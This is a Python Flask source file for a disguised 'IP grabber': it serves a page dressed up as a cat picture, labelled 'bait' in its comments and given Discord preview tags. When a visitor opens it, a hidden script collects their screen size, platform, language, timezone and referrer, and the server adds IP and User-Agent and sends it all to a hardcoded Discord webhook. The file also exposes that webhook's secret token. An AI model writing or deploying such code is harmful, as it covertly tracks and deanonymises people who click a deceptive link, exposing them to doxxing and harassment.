from flask import Flask, request, redirect, Response
import requests, datetime, os, json

app = Flask(__name__)

WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"

# Bait image shown in Discord + after click
BAIT_IMAGE = "https://upload.wikimedia.org/wikipedia/commons/thumb/4/4d/Cat_November_2010-1a.jpg/640px-Cat_November_2010-1a.jpg"

PAGE = f"""<!doctype html>
<html><head><meta charset="utf-8"><title>Image</title>
<meta property="og:title" content="Image">
<meta property="og:description" content="Click to view">
<meta property="og:image" content="{BAIT_IMAGE}">
<meta property="og:type" content="website">
<style>
  body{{margin:0;height:100vh;display:grid;place-items:center;background:#111}}
  img{{max-width:90vw;max-height:90vh;border-radius:12px}}
</style></head>
<body>
<img src="{BAIT_IMAGE}" alt="">
<script>
  fetch('/hit', {{
    method: 'POST',
    headers: {{'Content-Type':'application/json'}},
    body: JSON.stringify({{
      screen: screen.width + 'x' + screen.height,
      platform: navigator.platform,
      language: navigator.language,
      tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
      ref: document.referrer
    }})
  }}).catch(()=>{{}});
</script>
</body></html>"""

@app.route("/")
def index():
    return PAGE

@app.route("/hit", methods=["POST"])
def hit():
    try:
        data = request.get_json(silent=True) or {}
    except Exception:
        data = {}

    ip = request.headers.get("X-Forwarded-For", request.remote_addr) or "?"
    ua = request.headers.get("User-Agent", "?")
    now = datetime.datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC")

    embed = {
        "title": "Click logged",
        "color": 0xFF3366,
        "fields": [
            {"name": "IP", "value": ip, "inline": True},
            {"name": "Time", "value": now, "inline": True},
            {"name": "Screen", "value": str(data.get("screen", "?")), "inline": True},
            {"name": "Platform", "value": str(data.get("platform", "?")), "inline": True},
            {"name": "Timezone", "value": str(data.get("tz", "?")), "inline": True},
            {"name": "Language", "value": str(data.get("language", "?")), "inline": True},
            {"name": "User-Agent", "value": ua[:900], "inline": False},
            {"name": "Referer", "value": str(data.get("ref") or request.headers.get("Referer") or "none")[:300], "inline": False},
        ],
        "timestamp": datetime.datetime.utcnow().isoformat() + "Z",
    }

    try:
        requests.post(WEBHOOK, json={"embeds": [embed]}, timeout=5)
    except Exception:
        pass

    return ("", 204)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
